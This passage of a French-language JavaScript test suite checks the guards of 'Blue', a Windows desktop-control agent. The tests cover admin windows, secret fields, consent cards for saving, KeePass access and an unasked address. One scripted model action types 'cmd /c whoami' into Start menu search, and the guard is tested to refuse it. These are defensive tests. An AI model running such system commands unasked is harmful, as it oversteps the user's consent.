      try { r9 = await P.piloter({ tache: 'ouvre la calculatrice', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: ecran9, plateforme: 'win32', progres: () => {}, accord: async q => { cartes9.push(q); return false; } }); } catch (e) { r9 = { fin: 'exception', texte: e.message }; }
      finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const tous9 = [].concat(...claude.requetes.slice(n9).map(q => ((q.corps.messages || []).slice(-1)[0] || { content: [] }).content).filter(Array.isArray)), de9 = id => tous9.find(x => x.tool_use_id === 'toolu_' + id) || {};
      chk(r9 && r9.fin === 'fait' && joues9.join() === 'type:calculatrice' && de9('h1').is_error === true && /^Cette fenêtre tourne en administrateur : Windows bloque mes clics et ma frappe/.test(de9('h1').content) && de9('h2').is_error === true && /earlier computer action/.test(de9('h2').content)
        && cartes9.length === 1 && /^lancer « cmd \/c whoami » depuis la recherche du menu Démarrer/.test(cartes9[0]) && de9('h3').is_error === true && de9('h4').content === 'OK',
        'dans la boucle, une action vers une fenêtre en administrateur n\'est pas jouée (ni la suite du tour), et le modèle reçoit pourquoi ; une commande tapée dans la recherche du menu Démarrer attend la carte (refusée : pas tapée), le nom d\'une application y passe', { r9, joues9, cartes9, resultats: tous9.map(x => [x.tool_use_id, x.is_error, x.content]) });
    }
    claude.requetes.length = 0;
  }
  console.log('═══ LE PILOTAGE EN ARRIÈRE-PLAN (UI AUTOMATION) (dans Node seul)');
  {
    /* (03/12/2026) Le mode que la personne choisit au lieu du mode à l'écran : Blue agit sur l'application visée par
       l'accessibilité de Windows (UI Automation), sans bouger sa souris ni mettre la fenêtre devant ; elle continue de
       travailler ailleurs. Les deux boucles, contre un faux processus d'aide (ses fenêtres, leurs arbres, ses actions,
       notées) et un faux écran qui refuse toute capture et toute action : seules les fonctions des fenêtres sont
       offertes, l'arbre devient un texte numéroté (jamais la valeur d'un champ secret), un clic sur un élément qui
       engage passe par la carte de la garde (refusé, il n'est pas joué), un champ secret est refusé avant le processus
       d'aide, la fenêtre relue revient après chaque action, une fenêtre en administrateur est hors de portée, une
       application sensible attend l'accord, une fenêtre qui ne se décrit pas finit la tâche en le disant. Le vrai
       processus d'aide (PowerShell et son C#) a été joué sur une fenêtre d'essai, pas ici : la suite ne lance rien. */
    let P = null, G = null, E = null;
    try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    try { G = require(path.join(__dirname, '..', 'bureau', 'garde.cjs')); } catch (e) { }
    try { E = require(path.join(__dirname, '..', 'bureau', 'ecran.cjs')); } catch (e) { }
    if (!P || !G || !E) chk(false, 'le pilotage en arrière-plan (bureau/pilote.cjs, garde.cjs, ecran.cjs) se charge dans Node', { P: !!P, G: !!G, E: !!E });
    else {
      const NOMS_FOND = ['fenetres', 'lire_fenetre', 'cliquer_element', 'ecrire_element', 'choisir_element', 'cocher_element', 'defiler_element', 'deplier_element', 'terminer'];
      /* le faux processus d'aide : quatre fenêtres (une fiche, un canevas, une console en administrateur, KeePass) ; la
         fiche a un champ secret dont il donne même la valeur (elle ne doit jamais partir), « Enregistrer » et « Aide » ;
         « Aide » cliqué, la fiche relue montre « Aide ouverte » */
      const fauxFond = () => {
        const appels = [], etat = { nom: '', pays: 'France', coche: 'non', aide: false };
        const fen = [{ id: 101, titre: 'Fiche client - Gestion', app: { nom: 'gestion', classe: 'WindowsForms10' } }, { id: 102, titre: 'Jeu', app: { nom: 'jeu', classe: 'Canevas' } },
          { id: 103, titre: 'Console', app: { nom: 'mmc', classe: 'MMCMainFrame', admin: true } }, { id: 104, titre: 'Coffre - KeePass', app: { nom: 'KeePass', classe: 'WindowsForms10' } }];
        const cadre = [{ n: 90, type: 'TitleBar', nom: 'Barre', cadre: true }, { n: 91, type: 'Button', nom: 'Réduire', p: 'i', cadre: true }, { n: 92, type: 'Button', nom: 'Agrandir', p: 'i', cadre: true }, { n: 93, type: 'Button', nom: 'Fermer', p: 'i', cadre: true }];
        const arbre = id => { const f = fen.find(x => x.id === id) || fen[0]; return id === 102 ? { id: id, titre: f.titre, app: f.app, elements: [{ n: 1, type: 'Pane', nom: '' }, { n: 2, type: 'Button', nom: 'Jouer', p: 'i' }].concat(cadre) }
          : { id: id, titre: f.titre, app: f.app, elements: [{ n: 1, type: 'Text', nom: 'Nom' }, { n: 2, type: 'Edit', nom: 'Nom', p: 'v', v: etat.nom }, { n: 3, type: 'Edit', nom: 'Mot de passe', p: 'v', secret: true, v: 'motdepasse-qui-fuit' },
            { n: 4, type: 'ComboBox', nom: 'Pays', p: 'el', v: etat.pays, o: 'ferme' }, { n: 5, type: 'CheckBox', nom: 'Recevoir les nouvelles', p: 't', c: etat.coche },
            { n: 6, type: 'Button', nom: 'Enregistrer', p: 'i' }, { n: 7, type: 'Button', nom: 'Aide', p: 'i' }].concat(etat.aide ? [{ n: 8, type: 'Text', nom: 'Aide ouverte' }] : [], cadre) }; };
        return { appels,
          capturer: async () => { appels.push('CAPTURE'); throw new Error('aucune capture en arrière-plan'); },
          agir: async nom => { appels.push('ÉCRAN:' + nom); throw new Error('aucune action à l\'écran en arrière-plan'); },
          destinataires: async () => { appels.push('DESTINATAIRES'); return []; },
          fenetres: async () => { appels.push('fenetres'); return fen; },
          arbre: async id => { appels.push('arbre:' + id); return arbre(+id); },
          agirElement: async (quoi, n, texte) => {
            appels.push(quoi + ':' + n + (texte ? ':' + texte : ''));
            if (quoi === 'valeur') { etat.nom = texte; return { ok: true, fait: 'valeur', valeur: texte }; }
            if (quoi === 'choisir') { etat.pays = texte; return { ok: true, fait: 'choisi', valeur: texte }; }
            if (quoi === 'cocher') { etat.coche = texte; return { ok: true, fait: 'coche', etat: texte }; }
            if (quoi === 'invoquer' && n === 7) etat.aide = true;
            return { ok: true, fait: 'invoque' };
          } };
      };
      const outilF = (k, nom, entree) => ({ type: 'tool_use', id: 'toolu_' + k, name: nom, input: entree || {} });
      /* la boucle de Claude : lire la fiche ; écrire le nom et cliquer « Aide » ; écrire dans le champ secret (refusé
         avant le processus d'aide), cocher (pas joué) ; cliquer « Enregistrer » (la carte, refusée), choisir (pas joué) */
      const f1 = fauxFond(), cartes1 = [];
      claude.scenario = tour => [[outilF('f1', 'lire_fenetre', { fenetre: 101 })], [outilF('f2', 'ecrire_element', { n: 2, texte: 'Dupont' }), outilF('f3', 'cliquer_element', { n: 7 })],
        [outilF('f4', 'ecrire_element', { n: 3, texte: 'pirate' }), outilF('f5', 'cocher_element', { n: 5, oui: true })], [outilF('f6', 'cliquer_element', { n: 6 }), outilF('f7', 'choisir_element', { n: 4, option: 'Togo' })],
        [outilF('f8', 'terminer', { resume: 'J\'ai écrit le nom ; l\'enregistrement attend votre accord.' })]][Math.min(tour, 4)];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      const n1 = claude.requetes.length; let r1 = null;
      try { r1 = await P.piloter({ tache: 'remplis la fiche client', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: f1, arrierePlan: true, plateforme: 'win32', progres: () => {}, accord: async q => { cartes1.push(q); return false; } }); } catch (e) { r1 = { fin: 'exception', texte: e.message }; }
      finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const rq1 = claude.requetes.slice(n1), c1 = (rq1[0] || { corps: {} }).corps, outils1 = (c1.tools || []).map(t => t.name || t.type);
      const res1 = [].concat(...rq1.map(q => ((q.corps.messages || []).slice(-1)[0] || { content: [] }).content).filter(Array.isArray)), de1 = id => res1.find(x => x.tool_use_id === 'toolu_' + id) || {};
      const premier1 = JSON.stringify(((c1.messages || [])[0] || {}).content || ''), lu1 = String(de1('f1').content || '');
      chk(r1 && r1.fin === 'fait' && rq1.length === 5 && JSON.stringify(outils1.slice().sort()) === JSON.stringify(NOMS_FOND.concat(['demander_accord']).sort())
        && /arrière-plan/.test(JSON.stringify(c1.system || '')) && !/"type":"image"/.test(premier1) && /Fenêtres ouvertes \(4\)/.test(premier1) && /\[101\] « Fiche client - Gestion »/.test(premier1)
        && !f1.appels.some(x => /^(CAPTURE|ÉCRAN|DESTINATAIRES)/.test(x)) && r1.captures === 0,
        'en arrière-plan, la boucle de Claude n\'offre que les fonctions des fenêtres et de leurs éléments (ni le toolset de l\'écran, ni capture, ni souris) : la tâche part avec la liste des fenêtres, sans image', { r1, n: rq1.length, outils1, premier1: premier1.slice(0, 300), appels: f1.appels });
      chk(/\[3\] champ « Mot de passe » \(secret : ne le remplis jamais\)/.test(lu1) && /\[6\] bouton « Enregistrer » \(engage\)/.test(lu1) && /\[2\] champ « Nom » = ""/.test(lu1) && /\[5\] case « Recevoir les nouvelles » = non/.test(lu1)
        && /\[4\] liste « Pays » = "France" \(replié\)/.test(lu1) && !/\[7\][^\n]*\(engage\)/.test(lu1) && !rq1.some(q => JSON.stringify(q.corps).includes('motdepasse-qui-fuit')),
        'l\'arbre lu devient un texte numéroté (le type, le nom, la valeur, l\'état) ; un champ secret dit « (secret : ne le remplis jamais) », jamais sa valeur (même donnée par le processus d\'aide, elle ne part pas) ; « Enregistrer » est marqué (engage), « Aide » non', { lu1 });
      /* (03/12/2026, l'idée 4) deux gestes d'un même tour : la fenêtre n'est relue qu'après le dernier */
      chk(JSON.stringify(f1.appels) === JSON.stringify(['fenetres', 'arbre:101', 'valeur:2:Dupont', 'invoquer:7', 'arbre:101'])
        && /^Fait : \[2\] « Nom » contient maintenant "Dupont"\. \(La fenêtre sera relue après le dernier geste de ce tour\.\)$/.test(String(de1('f2').content)) && /La fenêtre relue :[\s\S]*\[2\] champ « Nom » = "Dupont"[\s\S]*\[8\] texte « Aide ouverte »/.test(String(de1('f3').content))
        && de1('f4').is_error === true && /champ secret/.test(String(de1('f4').content)) && de1('f5').is_error === true && /plus tôt dans ce tour/.test(String(de1('f5').content))
        && cartes1.length === 1 && /^cliquer « Enregistrer » dans « Fiche client - Gestion »/.test(cartes1[0]) && de1('f6').is_error === true && /refuse que tu cliques « Enregistrer »/.test(String(de1('f6').content)) && de1('f7').is_error === true
        && r1.actions === 4 && JSON.stringify(r1.fait) === JSON.stringify(['écrit « Dupont » dans « Nom »', 'clique « Aide »']) && /attend votre accord/.test(r1.texte || ''),
        'la fenêtre est relue après le dernier geste de chaque tour (deux gestes, une lecture) ; écrire dans un champ secret est refusé avant le processus d\'aide (et la suite du tour n\'est pas jouée) ; un clic sur « Enregistrer » (engage) attend la carte de la garde : refusé, il n\'est pas joué, ni la suite du tour ; « ce que j\'ai fait » compte les actions', { appels: f1.appels, cartes1, r1, resultats: res1.map(x => [x.tool_use_id, x.is_error, String(x.content).slice(0, 160)]) });
      claude.requetes.length = 0;
      /* la boucle au format OpenAI (NVIDIA, Gemini) : une console en administrateur, KeePass (refusé), la fiche ;
         « Enregistrer » deux fois (une carte) ; une adresse absente de la tâche à écrire (refusée) */
      const f2 = fauxFond(), cartes2 = [];
      const fo2 = await fauxOuvert(tour => [[appelO('b0', 'lire_fenetre', { fenetre: 103 })], [appelO('b1', 'lire_fenetre', { fenetre: 104 })], [appelO('b2', 'lire_fenetre', { fenetre: 101 })],
        [appelO('b3', 'cliquer_element', { n: 6 })], [appelO('b4', 'cliquer_element', { n: 6 })], [appelO('b5', 'ecrire_element', { n: 2, texte: 'voir www.ailleurs.exemple' })],
        [appelO('b6', 'terminer', { resume: 'Enregistré.' })]][Math.min(tour, 6)]);
      let r2 = null; try { r2 = await P.piloter({ tache: 'enregistre la fiche client', ouvert: { url: fo2.url, cle: 'nvapi-essai', modele: 'nvidia/essai', nom: 'NVIDIA' }, ecran: f2, arrierePlan: true, plateforme: 'win32', progres: () => {}, accord: async q => { cartes2.push(q); return /Enregistrer/.test(q); } }); } catch (e) { r2 = { fin: 'exception', texte: e.message }; }
      fo2.fermer();
      const q2 = (fo2.requetes[0] || {}).corps || {}, fns2 = (q2.tools || []).map(x => x.function && x.function.name), der2 = ((fo2.requetes[fo2.requetes.length - 1] || {}).corps || {}).messages || [];
      const sortie2 = id => String((der2.find(m => m.role === 'tool' && m.tool_call_id === id) || {}).content || '');
      chk(r2 && r2.fin === 'fait' && r2.texte === 'Enregistré.' && JSON.stringify(fns2.slice().sort()) === JSON.stringify(NOMS_FOND.slice().sort()) && !fo2.requetes.some(q => JSON.stringify(q.corps).includes('image_url'))
        && /Blue lui demande lui-même quand tu le cliques/.test(String(((q2.messages || [])[0] || {}).content)) && !f2.appels.some(x => /^(CAPTURE|ÉCRAN|DESTINATAIRES)/.test(x))
        && /^Cette fenêtre tourne en administrateur/.test(sortie2('b0')) && /^Non jouée : la personne refuse que tu agisses dans KeePass/.test(sortie2('b1'))
        && cartes2.length === 3 && /^agir dans KeePass, un gestionnaire de mots de passe/.test(cartes2[0]) && /^cliquer « Enregistrer »/.test(cartes2[1]) && /^taper l'adresse « www\.ailleurs\.exemple »/.test(cartes2[2])
        && JSON.stringify(f2.appels) === JSON.stringify(['fenetres', 'arbre:101', 'invoquer:6', 'arbre:101', 'invoquer:6', 'arbre:101']) && /refuse que tu tapes/.test(sortie2('b5')),
        'au format OpenAI (NVIDIA, Gemini) aussi, seules les fonctions des fenêtres, sans demander_accord ni image : une fenêtre en administrateur est hors de portée (ADMIN), sans être lue ; KeePass attend l\'accord (refusé : pas lu) ; « Enregistrer » attend la carte, une fois par élément ; une adresse absente de la tâche, à écrire, attend la sienne (refusée : pas écrite)', { r2, fns2, cartes2, appels: f2.appels, b0: sortie2('b0'), b1: sortie2('b1'), b5: sortie2('b5') });
      /* une fenêtre qui ne se décrit pas (un canevas : « Jouer » et sa barre de titre) : la tâche finit en le disant, dans
         les deux boucles, sans autre demande au service ni action */
      const f3 = fauxFond(), fo3 = await fauxOuvert(() => [appelO('j1', 'lire_fenetre', { fenetre: 102 }), appelO('j2', 'cliquer_element', { n: 2 })]);
      let r3 = null; try { r3 = await P.piloter({ tache: 'joue une partie', ouvert: { url: fo3.url, cle: 'nvapi-essai', modele: 'nvidia/essai', nom: 'NVIDIA' }, ecran: f3, arrierePlan: true, plateforme: 'win32', progres: () => {}, accord: async () => true }); } catch (e) { r3 = { fin: 'exception', texte: e.message }; }
      fo3.fermer();
      const f4 = fauxFond(); claude.scenario = () => [outilF('j3', 'lire_fenetre', { fenetre: 102 }), outilF('j4', 'cliquer_element', { n: 2 })];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let r4 = null; try { r4 = await P.piloter({ tache: 'joue une partie', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: f4, arrierePlan: true, plateforme: 'win32', progres: () => {}, accord: async () => true }); } catch (e) { r4 = { fin: 'exception', texte: e.message }; }
      finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      chk(r3 && r3.fin === 'erreur' && r3.texte === 'Cette fenêtre ne se décrit pas : il faut le mode à l\'écran.' && r3.ecranRequis === true && fo3.requetes.length === 1 && JSON.stringify(f3.appels) === JSON.stringify(['fenetres', 'arbre:102'])
        && r4 && r4.fin === 'erreur' && r4.texte === r3.texte && r4.ecranRequis === true && claude.requetes.length === 1 && JSON.stringify(f4.appels) === JSON.stringify(['fenetres', 'arbre:102']),
        'une fenêtre qui ne se décrit pas (moins de trois éléments sur lesquels agir hors de sa barre de titre : un canevas, Citrix) finit la tâche en le disant, « il faut le mode à l\'écran », dans les deux boucles, sans autre demande au service, sans action, et jamais par la souris', { r3, r4, a3: f3.appels, a4: f4.appels, n4: claude.requetes.length });
      claude.requetes.length = 0;
      /* le processus d'aide, seul : ailleurs que sous Windows, « pas disponible ici » ; chaque commande bornée (2 s pour
         lire) et arrêtable ; une lecture trop lente refaite une fois ; son erreur dite telle quelle */
      const plateforme = Object.getOwnPropertyDescriptor(process, 'platform'); let ailleurs = '';
      Object.defineProperty(process, 'platform', Object.assign({}, plateforme, { value: 'linux' }));
      try { await new E.Ecran({}).fenetres(); ailleurs = 'aucune erreur'; } catch (e) { ailleurs = String(e && e.message || e); } finally { Object.defineProperty(process, 'platform', plateforme); }
      const muet = new E.Ecran({ uia: () => new Promise(() => {}) }), t0 = Date.now(); let lent = null, arrete = '';
      try { await muet.fenetres(); lent = { m: 'aucune erreur' }; } catch (e) { lent = { m: String(e && e.message || e), lent: e && e.lent, ms: Date.now() - t0 }; }
      const ac = new AbortController(); setTimeout(() => ac.abort(), 60);
      try { await muet.agirElement('invoquer', 3, '', ac.signal); arrete = 'aucune erreur'; } catch (e) { arrete = e && e.arret ? 'arrêté' : String(e && e.message || e); }
      let k = 0; const deux = new E.Ecran({ uia: c => c.f === 'arbre' && k++ === 0 ? { ok: false, lent: true, erreur: 'la fenêtre ne se lit pas à temps' } : { ok: true, a: { id: 7, elements: [{ n: 1 }] } } });
      const relu = typeof deux.arbre === 'function' ? await deux.arbre(7).catch(e => ({ erreur: e.message })) : null;
      const plusLa = typeof E.Ecran.prototype.agirElement === 'function' ? await new E.Ecran({ uia: () => ({ ok: false, erreur: 'l\'élément [9] n\'est plus là (la fenêtre a changé)' }) }).agirElement('invoquer', 9, '').then(() => 'aucune erreur', e => e.message) : '';
      const inconnue = typeof E.Ecran.prototype.agirElement === 'function' ? await new E.Ecran({ uia: () => ({ ok: true }) }).agirElement('cliquer_partout', 1, '').then(() => 'aucune erreur', e => e.message) : '';
      chk(/pas disponible ici/.test(ailleurs) && lent && lent.lent === true && /ne vient pas à temps/.test(lent.m) && lent.ms >= 1900 && lent.ms < 3000 && arrete === 'arrêté'
        && relu && relu.id === 7 && k === 2 && /n'est plus là/.test(plusLa) && /action inconnue/.test(inconnue) && !!E.UIA && E.UIA.lire === 2000 && E.UIA.agir === 5000,
        'le processus d\'aide, seul : ailleurs que sous Windows, le mode dit « pas disponible ici » ; chaque commande est bornée (2 s pour lire, 5 s pour agir) et l\'arrêt la coupe ; une lecture trop lente est refaite une fois ; son erreur (« l\'élément n\'est plus là ») revient telle quelle ; une action inconnue est refusée', { ailleurs, lent, arrete, relu, k, plusLa, inconnue });
      /* la garde, seule : un élément qui engage, une carte par élément et par tâche ; un refus vaut pour la tâche ; nommé
         dans une carte de demander_accord acceptée, il ne redemande pas */
      const g5 = G.nouvelleGarde({ tache: 'remplis la fiche', plateforme: 'win32' }), fiche = { cle: '101:Button::enregistrer', nom: 'Enregistrer', ou: 'Fiche client' }, sup = { cle: '101:Button::supprimer', nom: 'Supprimer' };
      const a5 = typeof g5.element === 'function' ? g5.element(fiche) : null; if (a5 && a5.demande) g5.repondre(a5, true);
      const b5 = a5 ? g5.element(fiche) : null, c5 = a5 ? g5.element(sup) : null; if (c5 && c5.demande) g5.repondre(c5, false);
      const d5 = a5 ? g5.element(sup) : null, g6 = G.nouvelleGarde({ tache: 'envoie le courriel à Paul', plateforme: 'win32' }); g6.apprendre('cliquer « Envoyer » pour envoyer le courriel à Paul');
      const e5 = a5 ? g6.element({ cle: '7:Button::envoyer', nom: 'Envoyer' }) : null, f5 = a5 ? g6.element({ cle: '7:Button::payer', nom: 'Payer' }) : null;
      chk(!!a5 && !!a5.demande && a5.demande.action === 'cliquer « Enregistrer » dans « Fiche client », qui enregistre, envoie, valide, supprime ou paie' && !!b5 && !b5.demande && !b5.refus
        && !!c5 && !!c5.demande && !!d5 && /^Non jouée : la personne a déjà refusé que tu cliques « Supprimer »/.test(d5.refus || '') && !!e5 && !e5.demande && !e5.refus && !!f5 && !!f5.demande,
        'la garde, seule : un clic sur un élément qui engage demande l\'accord une fois par élément et par tâche ; un refus vaut pour la tâche ; un élément que la personne a lu, nommé, dans une carte de demander_accord acceptée ne redemande pas', { a5, b5, c5, d5, e5, f5 });
    }
    claude.requetes.length = 0;
  }
  console.log('═══ LE CURSEUR DE BLUE, LA PAUSE ET PLUSIEURS GESTES PAR TOUR (dans Node seul, 03/12/2026)');
  {
    /* (03/12/2026, les idées 2 à 4 de « Les agents qui manient le bureau » ; le propriétaire : « je valide tout … go »)
       Contre un faux processus d'aide (une note de frais) et un faux écran : plusieurs gestes sûrs d'un même tour joués dans
       l'ordre, la garde sur chacun, la fenêtre relue une fois après le dernier ; chaque geste annoncé au curseur de Blue
       (op.viser : le rectangle de l'élément en arrière-plan, le point visé à l'écran) ; la pause (op.enPause) : un geste
       décidé avant elle n'est pas joué après, le modèle le sait et regarde de nouveau (à l'écran : une capture neuve part
       avec ses réponses) ; le chemin du vrai curseur, qui glisse au lieu de sauter ; la fenêtre au premier plan, simulée. */
    let P = null, E = null;
    try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    try { E = require(path.join(__dirname, '..', 'bureau', 'ecran.cjs')); } catch (e) { }
    if (!P || !E) chk(false, 'bureau/pilote.cjs et ecran.cjs se chargent dans Node', { P: !!P, E: !!E });
    else {
      const fauxFrais = () => {
        const appels = [], v = { montant: '', motif: 'Repas', recu: 'non' };
        const fen = [{ id: 301, titre: 'Notes de frais', app: { nom: 'frais', classe: 'WindowsForms10' } }];
        const arbre = () => ({ id: 301, titre: 'Notes de frais', app: fen[0].app, elements: [{ n: 1, type: 'Text', nom: 'Montant', r: [100, 100, 80, 20] }, { n: 2, type: 'Edit', nom: 'Montant', p: 'v', v: v.montant, r: [200, 100, 160, 24] },
          { n: 3, type: 'ComboBox', nom: 'Motif', p: 'el', v: v.motif, o: 'ferme', r: [200, 140, 160, 24] }, { n: 4, type: 'CheckBox', nom: 'Reçu joint', p: 't', c: v.recu, r: [200, 180, 20, 20] },
          { n: 5, type: 'Edit', nom: 'Code', p: 'v', secret: true, r: [200, 220, 160, 24] }, { n: 6, type: 'Button', nom: 'Joindre un reçu', p: 'i', r: [200, 260, 120, 30] }] });
        return { appels,
          capturer: async () => { appels.push('CAPTURE'); throw new Error('aucune capture en arrière-plan'); }, agir: async nom => { appels.push('ÉCRAN:' + nom); throw new Error('non'); },
          fenetres: async () => { appels.push('fenetres'); return fen; }, arbre: async id => { appels.push('arbre:' + id); return arbre(); },
          agirElement: async (quoi, n, texte) => { appels.push(quoi + ':' + n + (texte ? ':' + texte : '')); if (quoi === 'valeur') v.montant = texte; if (quoi === 'choisir') v.motif = texte; if (quoi === 'cocher') v.recu = texte; return { ok: true, fait: quoi === 'valeur' ? 'valeur' : quoi === 'choisir' ? 'choisi' : quoi === 'cocher' ? 'coche' : 'invoque', valeur: texte, etat: texte }; } };
      };
      /* plusieurs gestes par tour (l'idée 4), au format OpenAI : écrire, choisir, cocher d'un coup (une demande au service,
         une lecture après le dernier) ; puis écrire, le champ secret (refusé), décocher (pas joué) */
      const f1 = fauxFrais(), vises1 = [];
      const fo1 = await fauxOuvert(tour => [[appelO('m0', 'lire_fenetre', { fenetre: 301 })],
        [appelO('m1', 'ecrire_element', { n: 2, texte: '124,50' }), appelO('m2', 'choisir_element', { n: 3, option: 'Taxi' }), appelO('m3', 'cocher_element', { n: 4, oui: true })],
        [appelO('m4', 'ecrire_element', { n: 2, texte: '125' }), appelO('m5', 'ecrire_element', { n: 5, texte: '1234' }), appelO('m6', 'cocher_element', { n: 4, oui: false })],
        [appelO('m7', 'terminer', { resume: 'La note de frais est remplie.' })]][Math.min(tour, 3)]);
      let r1 = null; try { r1 = await P.piloter({ tache: 'remplis la note de frais', ouvert: { url: fo1.url, cle: 'AQ.essai', modele: 'gemini-essai', nom: 'Gemini' }, ecran: f1, arrierePlan: true, plateforme: 'win32', progres: () => {}, accord: async () => true, viser: v => vises1.push(v) }); } catch (e) { r1 = { fin: 'exception', texte: e.message }; }
      fo1.fermer();
      const sys1 = String(((((fo1.requetes[0] || {}).corps || {}).messages || [])[0] || {}).content || ''), der1 = ((fo1.requetes[fo1.requetes.length - 1] || {}).corps || {}).messages || [];
      const sortie1 = id => String((der1.find(m => m.role === 'tool' && m.tool_call_id === id) || {}).content || '');
      chk(r1 && r1.fin === 'fait' && fo1.requetes.length === 4 && /Plusieurs gestes sûrs peuvent partir dans le même tour/.test(sys1)
        && JSON.stringify(f1.appels) === JSON.stringify(['fenetres', 'arbre:301', 'valeur:2:124,50', 'choisir:3:Taxi', 'cocher:4:oui', 'arbre:301', 'valeur:2:125', 'arbre:301']) && /La fenêtre relue :[\s\S]*« Montant » = "125"/.test(sortie1('m6'))
        && /La fenêtre sera relue après le dernier geste de ce tour/.test(sortie1('m1')) && /La fenêtre sera relue après le dernier geste/.test(sortie1('m2')) && /La fenêtre relue :[\s\S]*« Montant » = "124,50"[\s\S]*« Motif » = "Taxi"[\s\S]*« Reçu joint » = oui/.test(sortie1('m3'))
        && /champ secret/.test(sortie1('m5')) && /plus tôt dans ce tour|précédente de ce tour/.test(sortie1('m6')) && /La fenêtre sera relue/.test(sortie1('m4')),
        'plusieurs gestes sûrs d\'un même tour (l\'idée 4) : écrire, choisir et cocher partent d\'une seule demande au service, joués dans l\'ordre, la fenêtre relue une fois après le dernier ; la garde sur chacun (le champ secret refusé, la suite du tour pas jouée, la fenêtre relue après l\'échec) ; l\'invite le dit', { r1, n: fo1.requetes.length, appels: f1.appels, m1: sortie1('m1').slice(0, 120), m3: sortie1('m3').slice(0, 200), m5: sortie1('m5').slice(0, 120), m6: sortie1('m6').slice(0, 120) });
      /* le curseur de Blue (l'idée 2) : chaque geste annoncé avant de partir, avec le rectangle de son élément ; à l'écran,
         le point visé (ramené à l'écran), un geste sans point (taper) garde la place */
      const faux = { vue: { w: 1000, h: 500 }, versEcran: c => ({ x: c[0] * 2, y: c[1] * 2 }), capturer: async () => ({ media: 'image/jpeg', data: '/9j/', w: 1000, h: 500 }), agir: async () => ({ texte: 'OK' }), destinataires: async c => c.map(() => null), empreinte: async () => null };
      const vises2 = [];
      claude.scenario = tour => tour === 0 ? [action('v1', 'left_click', { coordinate: [100, 50] }), action('v2', 'type', { text: 'bonjour' })] : [{ type: 'text', text: 'Fini.' }];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let r2 = null; try { r2 = await P.piloter({ tache: 'écris bonjour', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: faux, progres: () => {}, accord: async () => true, viser: v => vises2.push(v) }); } catch (e) { r2 = { fin: 'exception', texte: e.message }; }
      finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      chk(vises1.length === 4 && JSON.stringify(vises1.map(v => [v.geste, v.rect && v.rect.join(','), v.fenetre])) === JSON.stringify([['ecrit', '200,100,160,24', 301], ['choisit', '200,140,160,24', 301], ['clic', '200,180,20,20', 301], ['ecrit', '200,100,160,24', 301]])
        && /^écrit « 124,50 » dans « Montant »$/.test(vises1[0].dit) && r2 && r2.fin === 'fait' && vises2.length === 2 && vises2[0].geste === 'clic' && vises2[0].point && vises2[0].point.x === 200 && vises2[0].point.y === 100 && vises2[1].geste === 'ecrit' && vises2[1].point === null,
        'le curseur de Blue (l\'idée 2) : chaque geste est annoncé avant de partir (op.viser), en arrière-plan avec le rectangle de son élément, lu dans l\'arbre ; à l\'écran avec le point visé, ramené à l\'écran (taper garde la place)', { vises1, vises2, r2 });
      /* la pause (l'idée 3) : en arrière-plan, elle vient entre deux gestes d'un tour ; le reste du tour n'est pas joué, et le
         modèle relit la fenêtre ; à l'écran (Claude), entre deux tours : rien ne part pendant la pause, puis une capture
         neuve part avec la demande suivante */
      const f3 = fauxFrais(); let nP = 0, enPause = false, attentes = 0;
      const pause3 = () => { if (!enPause) return Promise.resolve(nP); attentes++; return new Promise(ok => setTimeout(() => { enPause = false; ok(nP); }, 300)); };
      const fo3 = await fauxOuvert(tour => [[appelO('p0', 'lire_fenetre', { fenetre: 301 })],
        [appelO('p1', 'ecrire_element', { n: 2, texte: '80' }), appelO('p2', 'choisir_element', { n: 3, option: 'Hôtel' }), appelO('p3', 'cocher_element', { n: 4, oui: true })],
        [appelO('p4', 'lire_fenetre', { fenetre: 301 })], [appelO('p5', 'terminer', { resume: 'Fait.' })]][Math.min(tour, 3)]);
      let r3 = null; try { r3 = await P.piloter({ tache: 'remplis la note de frais', ouvert: { url: fo3.url, cle: 'AQ.essai', modele: 'gemini-essai', nom: 'Gemini' }, ecran: f3, arrierePlan: true, plateforme: 'win32', accord: async () => true,
        /* la personne entre dans la fenêtre juste après le premier geste du tour */
        progres: () => {}, viser: v => { if (v.dit && /^écrit « 80 »/.test(v.dit)) { nP++; enPause = true; } }, enPause: () => pause3() }); } catch (e) { r3 = { fin: 'exception', texte: e.message }; }
      fo3.fermer();
      const der3 = ((fo3.requetes[2] || {}).corps || {}).messages || [], sortie3 = id => String((der3.find(m => m.role === 'tool' && m.tool_call_id === id) || {}).content || '');
      const f4 = { vue: { w: 1000, h: 500 }, versEcran: c => ({ x: c[0], y: c[1] }), captures: 0, capturer: async () => { f4.captures++; return { media: 'image/jpeg', data: '/9j/' + f4.captures, w: 1000, h: 500 }; }, agir: async () => ({ texte: 'OK' }), destinataires: async c => c.map(() => null), empreinte: async () => null };
      let n4 = 0, en4 = false;
      claude.scenario = tour => tour === 0 ? [action('q1', 'left_click', { coordinate: [10, 10] })] : [{ type: 'text', text: 'Fini.' }];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      const n4a = claude.requetes.length; let r4 = null;
      try { r4 = await P.piloter({ tache: 'clique', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: f4, progres: () => {}, accord: async () => true, viser: () => { n4++; en4 = true; }, enPause: () => en4 ? new Promise(ok => setTimeout(() => { en4 = false; ok(n4); }, 200)) : Promise.resolve(n4) }); } catch (e) { r4 = { fin: 'exception', texte: e.message }; }
      finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const q4 = (claude.requetes[n4a + 1] || { corps: {} }).corps, dernier4 = ((q4.messages || []).slice(-1)[0] || { content: [] }).content || [];
